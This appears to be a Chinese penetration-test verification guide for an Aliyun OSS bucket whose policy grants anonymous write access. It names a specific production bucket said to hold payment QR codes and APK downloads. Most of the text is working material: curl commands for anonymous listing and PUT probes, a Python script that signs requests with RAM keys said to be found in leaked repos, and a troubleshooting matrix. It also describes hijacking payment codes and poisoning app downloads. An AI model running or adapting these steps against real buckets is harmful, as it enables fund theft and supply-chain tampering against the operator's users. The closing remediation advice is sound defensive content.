# 阿里云 OSS 桶策略 Principal "*" → 匿名覆盖写入（生产静态资源桶）

## 一句话
Bucket Policy 对 Principal `"*"` 授予 `oss:PutObject`，任意匿名者零凭据即可新增/覆盖桶内任意对象键；
配合 `public-read`，写入结果立即对外生效 → 静态资源/收款二维码/APK 分发内容可被篡改。

## 前置条件
| 项 | 要求 |
|---|---|
| 网络 | 可直连 `<BUCKET>.oss-<REGION>.aliyuncs.com`（走代理会得到假响应，务必 `--noproxy '*'`） |
| 匿名写 | **不需要凭据**（策略 Principal=`*`） |
| 读 acl/policy/versions | 需要一枚对该桶有 `GetBucketPolicy`/`GetBucketAcl` 权限的 RAM AK/SK（常见来源：源码仓 application-prod.yml、桶内 fat JAR、CI 产物） |
| 边界 | 只读验证优先；确需写探针时只写唯一 canary，不覆盖任何已存在业务对象；策略无 DeleteObject 时探针无法自行清理 |

## 目标示例（本次验证对象）
- 端点：`https://vietnam-travel-image.oss-ap-southeast-3.aliyuncs.com`
- ACL：`public-read`（可列 877 对象）
- Policy：`Principal ["*","<aliyun-uid>"]`、`Resource acs:oss:*:<uid>:vietnam-travel-image/*`、
  `Action` 含 `oss:GetObject / oss:PutObject / oss:PutObjectAcl / oss:ListObjects / oss:AbortMultipartUpload /
  oss:ListParts / oss:RestoreObject / oss:PublishRtmpStream / oss:ListObjectVersions / oss:GetObjectVersion ...`，
  **不含 DeleteObject**
- 关键业务对象：`NB-PAY/app/image/*`（App 充值收款二维码）、`website/*`、APK 分发文件

## 步骤 1 · 匿名列桶（零凭据）
```bash
curl -sS --noproxy '*' \
  'https://vietnam-travel-image.oss-ap-southeast-3.aliyuncs.com/?list-type=2&max-keys=1000' \
  -o list.xml -w 'HTTP %{http_code}\n'
```
判据：`200` + `<ListBucketResult>` + 有 `<Key>` 列表。

## 步骤 2 · 匿名读取第三方写入对象（证明匿名写已生效）
```bash
curl -sS --noproxy '*' \
  'https://vietnam-travel-image.oss-ap-southeast-3.aliyuncs.com/pentest-scope-check/.scope-check.txt' \
  -w '\nHTTP %{http_code} %{size_download}B\n'
```
期望：`200`，内容 `cloud-credential-scope-check 2026-11-19`。
桶内其它同类第三方写入证据（只读枚举即可看到）：
`i218846/anon-put-proof.txt`、`i2361/anon-write.txt`、`pentest-probe/i65948-anon-write.txt`、
`pentest-probe/i9993-write-check.txt`、`vt/probe/vta-oss-write-probe.html`、`inbox/*`。

## 步骤 3 · 签名读取 ACL / Policy / 版本历史
```python
import hmac, hashlib, base64, datetime, requests

AK, SK = '<REDACTED>', '<REDACTED>'          # RAM 子用户，需 GetBucketPolicy/GetBucketAcl
B, REGION = 'vietnam-travel-image', 'ap-southeast-3'
HOST = f'{B}.oss-{REGION}.aliyuncs.com'

def hdr(method, sub):
    d = datetime.datetime.utcnow().strftime('%a, %d %b %Y %H:%M:%S GMT')
    sts = f'{method}\n\n\n{d}\n/{B}/{sub}'
    sig = base64.b64encode(hmac.new(SK.encode(), sts.encode(), hashlib.sha1).digest()).decode()
    return {'Date': d, 'Authorization': f'OSS {AK}:{sig}'}

s = requests.Session(); s.trust_env = False          # 关键：绕开环境代理
for sub in ('?acl', '?policy', '?versions&max-keys=1000'):
    r = s.get(f'https://{HOST}/{sub}', headers=hdr('GET', sub), timeout=15, verify=False)
    print('==', sub, r.status_code); print(r.text[:1200])
```
判据：
- `?acl` → `200 <Grant>public-read</Grant>`
- `?policy` → `200` JSON，`Principal` 含 `"*"` 且 `Action` 含 `oss:PutObject`
- `?versions` → `200 <ListVersionsResult>`，可见近期 `<LastModified>` 的陌生 Key（第三方仍在写）

## 步骤 4 · 写探针（仅在明确授权写入时）
```bash
KEY="pentest-$(date +%s)/probe.txt"
printf 'ARTEX-write-probe-%s' "$(date +%s)" > /tmp/probe.bin
curl -sS --noproxy '*' -X PUT --data-binary @/tmp/probe.bin \
  "https://vietnam-travel-image.oss-ap-southeast-3.aliyuncs.com/$KEY" \
  -w 'HTTP %{http_code}\n'
curl -sS --noproxy '*' "https://vietnam-travel-image.oss-ap-southeast-3.aliyuncs.com/$KEY" \
  -w '\nHTTP %{http_code}\n'
```
判据：PUT `200`（回 ETag），GET `200` 且字节一致。
**注意**：策略无 `oss:DeleteObject` → 探针删不掉，故只写一个最小 canary；绝不对既有业务键（收款二维码、图片、APK）做原地覆盖。

## 判定矩阵 / 常见失败原因
| 现象 | 含义 |
|---|---|
| 匿名 List 200 + Policy 含 `*`/PutObject | ✅ 匿名可写成立 |
| 匿名 List 200，PUT 403 AccessDenied | 只读桶；策略 Principal 非 `*` 或 Action 无 PutObject |
| PUT 403 InvalidAccessKeyId / SignatureDoesNotMatch | 签名串问题（canonicalized resource 形如 `/<bucket>/?policy`，`?` 不能丢），与匿名写无关 |
| PUT 200 但 GET 404 / 内容不同 | 打到了 CDN/自定义域或跨 region 端点，改用桶原生域名 |
| 200 但返回 HTML 而非 OSS XML | 本机代理/TUN 拦截页，`--noproxy '*'`、`trust_env=False` 重打 |
| `?policy` 403 | AK 无 GetBucketPolicy 权限；匿名不代表能读策略，需另找凭据或直接做写探针 |

## 影响表述
- 读（Data Exposure）：全桶对象匿名可列可下载，含收款二维码、KYC/证件、静态资源与 APK。
- 写（Data Tampering / Integrity）：匿名覆盖同名键 → 收款码换绑（资金劫持）、官网/APP 下发投毒（供应链）、可托管任意 HTML/JS 做钓鱼落地页。
- 无 DeleteObject 不降低严重度：覆盖与删除在完整性上等效。

## 修复建议
1. 删除 Principal `"*"` 的 PutObject 授予，写操作只允许受信 RAM 角色/签名 URL；
2. 桶 ACL 改 private，读经 CDN 或签名 URL 分发；
3. 对 `NB-PAY/` 等资金相关前缀单独收紧策略并开启版本控制/合规保留；
4. 轮换已泄露的 RAM AK/SK，审计 ObjectVersion 中的陌生写入。